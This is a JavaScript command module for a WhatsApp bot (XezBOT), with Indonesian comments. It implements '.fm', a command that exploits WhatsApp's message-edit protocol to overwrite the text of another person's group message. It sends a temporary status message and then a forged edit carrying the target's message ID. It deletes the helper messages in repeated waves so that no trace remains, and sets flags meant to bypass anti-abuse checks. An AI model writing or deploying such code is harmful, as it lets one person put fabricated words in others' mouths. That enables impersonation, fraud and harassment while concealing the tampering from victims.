/**
 * .fm / .fakemsg (Fake Message / Edit Pesan Orang Asli Tanpa Jejak)
 * XezBOT / botwaxez
 */

const { generateMessageIDV2 } = require('@whiskeysockets/baileys');
const delay = ms => new Promise(resolve => setTimeout(resolve, ms));

function getContextInfo(msg) {
    if (!msg || !msg.message) return null;
    let m = msg.message;
    while (m) {
        if (m.ephemeralMessage?.message) m = m.ephemeralMessage.message;
        else if (m.viewOnceMessage?.message) m = m.viewOnceMessage.message;
        else if (m.viewOnceMessageV2?.message) m = m.viewOnceMessageV2.message;
        else if (m.documentWithCaptionMessage?.message) m = m.documentWithCaptionMessage.message;
        else if (m.groupStatusMessageV2?.message) m = m.groupStatusMessageV2.message;
        else if (m.botForwardedMessage?.message) m = m.botForwardedMessage.message;
        else break;
    }
    return (
        m.extendedTextMessage?.contextInfo ||
        m.imageMessage?.contextInfo ||
        m.videoMessage?.contextInfo ||
        m.audioMessage?.contextInfo ||
        m.documentMessage?.contextInfo ||
        m.stickerMessage?.contextInfo ||
        m.interactiveResponseMessage?.contextInfo ||
        m.buttonsResponseMessage?.contextInfo ||
        m.listResponseMessage?.contextInfo ||
        m.templateButtonReplyMessage?.contextInfo ||
        m.conversationContextInfo?.contextInfo ||
        m.contextInfo ||
        null
    );
}

module.exports = {
    name: 'fm',
    aliases: ['fakemsg', 'fakemessage'],
    ownerOnly: true,
    description: 'Fake Message (Mengedit teks pesan orang lain di grup secara langsung)',
    async execute({ sock, from, msg, args, isOwner }) {
        if (!isOwner) return;

        const contextInfo = getContextInfo(msg);
        const stanzaId = contextInfo?.stanzaId;

        if (!stanzaId) {
            return await sock.sendMessage(from, { 
                text: '❌ *Harap Reply Pesan Target!*\n\n💡 *Cara Pakai:*\n1. Reply / balas pesan yang ingin Anda ubah teksnya.\n2. Ketik: `.fm <teks baru>`\n\nContoh: `.fm Halo saya ganteng`' 
            }, { quoted: msg });
        }

        const replacementText = args.join(' ').trim();
        if (!replacementText) {
            return await sock.sendMessage(from, { 
                text: '❌ *Teks pengganti tidak boleh kosong!*\n\nContoh: `.fm Halo dunia`' 
            }, { quoted: msg });
        }

        try {
            console.log(`[FM] Menjalankan exploit edit pesan pada stanzaId: ${stanzaId}`);

            const myPn = sock.user?.id ? `${sock.user.id.split(':')[0]}@s.whatsapp.net` : undefined;
            const myLid = sock.user?.lid ? `${sock.user.lid.split(':')[0]}@lid` : undefined;
            let addressingMode = 'lid';
            if (from && from.endsWith('@g.us')) {
                try {
                    const gMeta = await sock.groupMetadata(from).catch(() => null);
                    if (gMeta?.addressingMode) addressingMode = gMeta.addressingMode;
                } catch (_) {}
            }
            const primaryPart = (addressingMode === 'lid' && myLid) ? myLid : (myPn || myLid);
            const secondaryPart = (primaryPart === myLid) ? myPn : myLid;

            const bypassOpts = { skipAntiCrm: true, _antiCrmBypass: true, isDelm: true };
            const statusMetaNodes = [{ tag: 'meta', attrs: { is_group_status: 'true' } }];

            // Step 1: Kirim temporary groupStatusMessageV2 kosong (persis pola zero-trace .delm)
            const tempId = await sock.relayMessage(
                from,
                {
                    groupStatusMessageV2: {
                        message: {
                            extendedTextMessage: {
                                text: '',
                                contextInfo: {
                                    isGroupStatus: true,
                                },
                            },
                        },
                    },
                },
                { ...bypassOpts }
            );

            // Step 2: Overwrite stanzaId target via protocolMessage type 14
            const tempId2 = await sock.relayMessage(
                from,
                {
                    protocolMessage: {
                        key: {
                            jid: from,
                            fromMe: true,
                            id: tempId,
                        },
                        type: 14,
                        editedMessage: {
                            extendedTextMessage: {
                                text: replacementText,
                                contextInfo: {
                                    isGroupStatus: false,
                                },
                            },
                        },
                    },
                },
                {
                    messageId: stanzaId,
                    ...bypassOpts,
                }
            );

            await delay(100);

            // Step 3: Hapus tempId2 (1x) + hapus tempId (status grup) zero-trace dengan meta is_group_status + edit="7"
            const keyStatusPrimary = { remoteJid: from, id: tempId, fromMe: true, ...(primaryPart ? { participant: primaryPart } : {}) };
            const keyStatusSimple = { remoteJid: from, id: tempId, fromMe: true };

            await Promise.allSettled([
                sock.sendMessage(from, { delete: { remoteJid: from, id: tempId2, fromMe: true } }, { ...bypassOpts }),
                sock.sendMessage(from, { delete: keyStatusSimple }, { ...bypassOpts }),
                sock.relayMessage(from, {
                    protocolMessage: { key: keyStatusPrimary, type: 0 }
                }, {
                    messageId: generateMessageIDV2(sock.user?.id),
                    additionalAttributes: { edit: '7' },
                    additionalNodes: statusMetaNodes,
                    ...bypassOpts
                }),
                sock.relayMessage(from, {
                    protocolMessage: { key: keyStatusSimple, type: 0 }
                }, {
                    messageId: generateMessageIDV2(sock.user?.id),
                    additionalAttributes: { edit: '7' },
                    additionalNodes: statusMetaNodes,
                    ...bypassOpts
                }),
                ...(secondaryPart ? [
                    sock.relayMessage(from, {
                        protocolMessage: {
                            key: { remoteJid: from, id: tempId, fromMe: true, participant: secondaryPart },
                            type: 0
                        }
                    }, {
                        messageId: generateMessageIDV2(sock.user?.id),
                        additionalAttributes: { edit: '7' },
                        additionalNodes: statusMetaNodes,
                        ...bypassOpts
                    })
                ] : [])
            ]);

            // Wave-2 hanya untuk tempId (status grup) agar bersih di status ring tanpa menyentuh tempId2
            await delay(600);
            await Promise.allSettled([
                sock.relayMessage(from, {
                    protocolMessage: { key: keyStatusPrimary, type: 0 }
                }, {
                    messageId: generateMessageIDV2(sock.user?.id),
                    additionalAttributes: { edit: '7' },
                    additionalNodes: statusMetaNodes,
                    ...bypassOpts
                }),
                sock.relayMessage(from, {
                    protocolMessage: { key: keyStatusSimple, type: 0 }
                }, {
                    messageId: generateMessageIDV2(sock.user?.id),
                    additionalAttributes: { edit: '7' },
                    additionalNodes: statusMetaNodes,
                    ...bypassOpts
                })
            ]);

            console.log(`[FM] ✅ Sukses mengedit teks pesan asli tanpa jejak SWGC: ${stanzaId} | tempId=${tempId}`);
        } catch (e) {
            console.error('[fakemsg]', e);
            await sock.sendMessage(from, { text: '❌ Error: ' + (e?.message || e) }, { quoted: msg });
        }
    }
};

